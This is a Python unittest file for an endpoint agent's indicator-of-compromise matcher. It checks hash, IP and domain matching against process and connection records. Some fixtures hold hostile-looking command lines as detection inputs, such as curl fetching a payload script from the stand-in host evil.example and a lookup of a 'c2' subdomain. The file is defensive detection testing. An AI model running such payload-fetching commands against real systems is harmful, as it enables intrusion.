"""IOC matcher: a matching sha256 (over a temp 'binary') and a matching
outbound IP are found; an empty / missing cache is a no-op."""

from __future__ import annotations

import hashlib
import json
import os
import tempfile
import unittest

from apps.agent.solen_agent.collect import ioc


class TestLoadIocs(unittest.TestCase):
    def test_missing_file_is_noop(self):
        self.assertEqual(ioc.load_iocs('/nonexistent/iocs.json'), {})

    def test_malformed_file_is_noop(self):
        with tempfile.NamedTemporaryFile('w', suffix='.json', delete=False) as f:
            f.write('{ not valid json')
            path = f.name
        try:
            self.assertEqual(ioc.load_iocs(path), {})
        finally:
            os.unlink(path)

    def test_loads_and_normalizes(self):
        with tempfile.NamedTemporaryFile('w', suffix='.json', delete=False) as f:
            json.dump({'sha256': ['ABCDEF'], 'ips': ['1.2.3.4'], 'domains': []}, f)
            path = f.name
        try:
            iocs = ioc.load_iocs(path)
            self.assertIn('abcdef', iocs['sha256'])  # lower-cased
            self.assertIn('1.2.3.4', iocs['ips'])
        finally:
            os.unlink(path)


class TestMatchIocs(unittest.TestCase):
    def test_empty_iocs_is_noop(self):
        procs = [{'pid': 1, 'exe': '/bin/sh'}]
        self.assertEqual(ioc.match_iocs(procs, [], {}), [])
        self.assertEqual(ioc.match_iocs(procs, [], None), [])

    def test_hash_match(self):
        with tempfile.TemporaryDirectory() as d:
            binpath = os.path.join(d, 'evil')
            with open(binpath, 'wb') as f:
                f.write(b'malware-bytes')
            digest = hashlib.sha256(b'malware-bytes').hexdigest()
            iocs = {'sha256': {digest}, 'ips': set(), 'domains': set(),
                    'meta': {digest: {'severity': 'critical', 'mitre': 'T1204',
                                      'desc': 'known dropper'}}}
            procs = [{'pid': 42, 'exe': binpath}]
            findings = ioc.match_iocs(procs, [], iocs)
            self.assertEqual(len(findings), 1)
            f = findings[0]
            self.assertEqual(f['indicator_type'], 'sha256')
            self.assertEqual(f['value'], digest)
            self.assertEqual(f['pid'], 42)
            self.assertEqual(f['severity'], 'critical')
            self.assertEqual(f['mitre'], 'T1204')
            self.assertEqual(f['desc'], 'known dropper')

    def test_description_key_surfaces_in_desc(self):
        # Finding 1: the backend feed writes per-indicator descriptions under
        # the key `description` (api/iocs._build_feed), not `desc`. The agent
        # must surface it in the finding's `desc` (reading only `desc` dropped
        # every backend-supplied description). severity/mitre already matched.
        with tempfile.TemporaryDirectory() as d:
            binpath = os.path.join(d, 'evil')
            with open(binpath, 'wb') as f:
                f.write(b'malware-bytes')
            digest = hashlib.sha256(b'malware-bytes').hexdigest()
            iocs = {'sha256': {digest}, 'ips': set(), 'domains': set(),
                    'meta': {digest: {'severity': 'critical', 'mitre': 'T1204',
                                      'description': 'feed-supplied desc'}}}
            procs = [{'pid': 42, 'exe': binpath}]
            findings = ioc.match_iocs(procs, [], iocs)
            self.assertEqual(len(findings), 1)
            self.assertEqual(findings[0]['desc'], 'feed-supplied desc')

    def test_hash_no_match(self):
        with tempfile.TemporaryDirectory() as d:
            binpath = os.path.join(d, 'clean')
            with open(binpath, 'wb') as f:
                f.write(b'benign')
            iocs = {'sha256': {'0' * 64}, 'ips': set(), 'domains': set(), 'meta': {}}
            self.assertEqual(ioc.match_iocs([{'pid': 1, 'exe': binpath}], [], iocs), [])

    def test_unreadable_exe_skipped(self):
        iocs = {'sha256': {'0' * 64}, 'ips': set(), 'domains': set(), 'meta': {}}
        procs = [{'pid': 1, 'exe': '/nonexistent/binary'}]
        # No crash, no match.
        self.assertEqual(ioc.match_iocs(procs, [], iocs), [])

    def test_ip_match(self):
        iocs = {'sha256': set(), 'ips': {'203.0.113.9'}, 'domains': set(), 'meta': {}}
        conns = [{'raddr_ip': '203.0.113.9', 'pid': 77}]
        findings = ioc.match_iocs([], conns, iocs)
        self.assertEqual(len(findings), 1)
        f = findings[0]
        self.assertEqual(f['indicator_type'], 'ip')
        self.assertEqual(f['value'], '203.0.113.9')
        self.assertEqual(f['pid'], 77)
        self.assertEqual(f['mitre'], 'T1071')  # default IP mitre

    def test_ip_no_match(self):
        iocs = {'sha256': set(), 'ips': {'203.0.113.9'}, 'domains': set(), 'meta': {}}
        conns = [{'raddr_ip': '10.0.0.1', 'pid': 1}]
        self.assertEqual(ioc.match_iocs([], conns, iocs), [])

    def test_hash_cap_bounds_work(self):
        with tempfile.TemporaryDirectory() as d:
            # Many distinct exes; only hash_cap of them get hashed.
            procs = []
            for i in range(10):
                p = os.path.join(d, f'b{i}')
                with open(p, 'wb') as f:
                    f.write(f'x{i}'.encode())
                procs.append({'pid': i, 'exe': p})
            iocs = {'sha256': {'0' * 64}, 'ips': set(), 'domains': set(), 'meta': {}}
            # Should not raise regardless of cap.
            self.assertEqual(ioc.match_iocs(procs, [], iocs, hash_cap=3), [])

    def test_suspicious_path_hashed_despite_many_benign_first(self):
        # Finding 4: an attacker who spawns 40+ benign processes before their
        # payload must NOT push the payload past hash_cap. A binary under /tmp
        # is prioritized and hashed even when many benign procs precede it.
        # Benign processes live OUTSIDE a suspicious dir (priority 1); the
        # payload lives in /tmp (priority 0) so the prioritizer hashes it first.
        with tempfile.TemporaryDirectory(dir=os.getcwd()) as benign_d:
            tmp_d = '/tmp'  # a real world-writable dir matched by the prioritizer
            payload = os.path.join(tmp_d, f'solen_test_payload_{os.getpid()}')
            with open(payload, 'wb') as f:
                f.write(b'staged-malware')
            try:
                digest = hashlib.sha256(b'staged-malware').hexdigest()
                # 50 benign processes from a normal dir FIRST, payload LAST.
                procs = []
                for i in range(50):
                    p = os.path.join(benign_d, f'b{i}')
                    with open(p, 'wb') as bf:
                        bf.write(f'benign{i}'.encode())
                    procs.append({'pid': i, 'exe': p})
                procs.append({'pid': 999, 'exe': payload})
                iocs = {'sha256': {digest}, 'ips': set(), 'domains': set(),
                        'meta': {}}
                findings = ioc.match_iocs(procs, [], iocs, hash_cap=40)
                self.assertEqual(len(findings), 1)
                self.assertEqual(findings[0]['value'], digest)
                self.assertEqual(findings[0]['pid'], 999)
            finally:
                os.unlink(payload)

    def test_oversized_exe_not_hashed(self):
        # _hash_file caps at _MAX_HASH_BYTES; an oversized file is skipped
        # (None) rather than streamed.
        with tempfile.TemporaryDirectory() as d:
            big = os.path.join(d, 'big')
            with open(big, 'wb') as f:
                f.truncate(ioc._MAX_HASH_BYTES + 1)  # sparse, no real bytes
            self.assertIsNone(ioc._hash_file(big))


class TestDomainMatch(unittest.TestCase):
    def test_domain_matches_cmdline_url(self):
        # Finding 3: a domain IOC matches a hostname appearing in a process
        # cmdline (the only hostname signal available without DNS telemetry).
        iocs = {'sha256': set(), 'ips': set(), 'domains': {'evil.example'},
                'meta': {}}
        procs = [{'pid': 13, 'exe': '/usr/bin/curl',
                  'cmdline': ['curl', '-s', 'https://evil.example/payload.sh']}]
        findings = ioc.match_iocs(procs, [], iocs)
        self.assertEqual(len(findings), 1)
        f = findings[0]
        self.assertEqual(f['indicator_type'], 'domain')
        self.assertEqual(f['value'], 'evil.example')
        self.assertEqual(f['pid'], 13)
        self.assertEqual(f['mitre'], 'T1071')

    def test_domain_matches_subdomain(self):
        iocs = {'sha256': set(), 'ips': set(), 'domains': {'evil.example'},
                'meta': {}}
        procs = [{'pid': 14, 'exe': '/usr/bin/nslookup',
                  'cmdline': ['nslookup', 'c2.evil.example']}]
        findings = ioc.match_iocs(procs, [], iocs)
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0]['value'], 'evil.example')
        self.assertEqual(findings[0]['observed_host'], 'c2.evil.example')

    def test_domain_no_match_for_unrelated_host(self):
        iocs = {'sha256': set(), 'ips': set(), 'domains': {'evil.example'},
                'meta': {}}
        procs = [{'pid': 15, 'exe': '/usr/bin/curl',
                  'cmdline': ['curl', 'https://good.example/ok']}]
        self.assertEqual(ioc.match_iocs(procs, [], iocs), [])
        # A lookalike that merely contains the string isn't a subdomain match.
        procs2 = [{'pid': 16, 'exe': '/usr/bin/curl',
                   'cmdline': ['curl', 'https://notevil.example/ok']}]
        self.assertEqual(ioc.match_iocs(procs2, [], iocs), [])

    def test_domain_url_userinfo_uses_true_host(self):
        # Finding 16: a URL with userinfo (`http://good.tld@evil.example/`) must
        # match the TRUE host (evil.example), not the userinfo portion.
        iocs = {'sha256': set(), 'ips': set(), 'domains': {'evil.example'},
                'meta': {}}
        procs = [{'pid': 17, 'exe': '/usr/bin/curl',
                  'cmdline': ['curl', 'http://good.tld@evil.example/x']}]
        findings = ioc.match_iocs(procs, [], iocs)
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0]['observed_host'], 'evil.example')

    def test_domain_url_userinfo_does_not_match_userinfo_host(self):
        # The benign host embedded as userinfo must NOT trigger a match.
        iocs = {'sha256': set(), 'ips': set(), 'domains': {'good.tld'},
                'meta': {}}
        procs = [{'pid': 18, 'exe': '/usr/bin/curl',
                  'cmdline': ['curl', 'http://good.tld@evil.example/x']}]
        self.assertEqual(ioc.match_iocs(procs, [], iocs), [])

    def test_domain_url_with_port_stripped(self):
        iocs = {'sha256': set(), 'ips': set(), 'domains': {'evil.example'},
                'meta': {}}
        procs = [{'pid': 19, 'exe': '/usr/bin/curl',
                  'cmdline': ['curl', 'https://evil.example:8443/x']}]
        findings = ioc.match_iocs(procs, [], iocs)
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0]['observed_host'], 'evil.example')

    def test_domain_no_cmdline_no_match(self):
        # No cmdline (e.g. a domain reached via resolved IP) is silently missed
        # — documented gap, must not raise.
        iocs = {'sha256': set(), 'ips': set(), 'domains': {'evil.example'},
                'meta': {}}
        self.assertEqual(ioc.match_iocs([{'pid': 1, 'exe': '/bin/x'}], [], iocs), [])

    def test_host_token_only_strips_numeric_port(self):
        # Round 2 finding 5: a bare token with exactly one ':' was split as
        # host:port unconditionally, so a Windows path `C:\foo` produced a
        # spurious single-label host `c`, and `label:thing` injected a false
        # host. Only an all-digit suffix is a port.
        self.assertEqual(ioc._host_from_token('evil.example:8443'), 'evil.example')
        # Non-numeric suffix → not a port; the whole token is the candidate.
        self.assertIsNone(ioc._host_from_token('c:\\windows\\system32'))
        self.assertIsNone(ioc._host_from_token('label:thing'))

    def test_windows_path_token_does_not_inject_false_host(self):
        # The `c` label from `C:\...` must not match a single-label domain IOC.
        iocs = {'sha256': set(), 'ips': set(), 'domains': {'c'}, 'meta': {}}
        procs = [{'pid': 21, 'exe': '/bin/x',
                  'cmdline': ['tool', 'C:\\Users\\me\\app.exe']}]
        self.assertEqual(ioc.match_iocs(procs, [], iocs), [])


class TestIpNormalization(unittest.TestCase):
    def test_noncanonical_ipv6_feed_matches(self):
        # Finding 7: a non-canonical IPv6 feed entry must still match the
        # canonical observed address (both normalized via ipaddress).
        iocs = {'sha256': set(), 'domains': set(), 'meta': {},
                'ips': {'2001:0db8:0000:0000:0000:0000:0000:0001'}}
        conns = [{'raddr_ip': '2001:db8::1', 'pid': 5}]
        findings = ioc.match_iocs([], conns, iocs)
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0]['indicator_type'], 'ip')

    def test_ipv4_mapped_feed_matches_ipv4(self):
        # ::ffff:a.b.c.d in the feed unwraps to the IPv4 address.
        iocs = {'sha256': set(), 'domains': set(), 'meta': {},
                'ips': {'::ffff:203.0.113.9'}}
        conns = [{'raddr_ip': '203.0.113.9', 'pid': 6}]
        self.assertEqual(len(ioc.match_iocs([], conns, iocs)), 1)

    def test_unparseable_ip_falls_back_to_string(self):
        # Garbage values must not raise; they fall back to string compare.
        iocs = {'sha256': set(), 'domains': set(), 'meta': {},
                'ips': {'not-an-ip'}}
        conns = [{'raddr_ip': 'not-an-ip', 'pid': 7}]
        self.assertEqual(len(ioc.match_iocs([], conns, iocs)), 1)


if __name__ == '__main__':
    unittest.main()
